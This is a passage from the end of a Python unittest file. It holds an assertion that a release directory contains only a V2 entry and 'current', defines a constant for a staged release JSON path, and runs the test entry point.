        self.assertEqual(sorted(os.listdir(self.root)), sorted([V2, "current"]), "the seed was copied anyway")


STAGED = os.path.join(".release", "staged.json")


if __name__ == "__main__":
    unittest.main(verbosity=1)
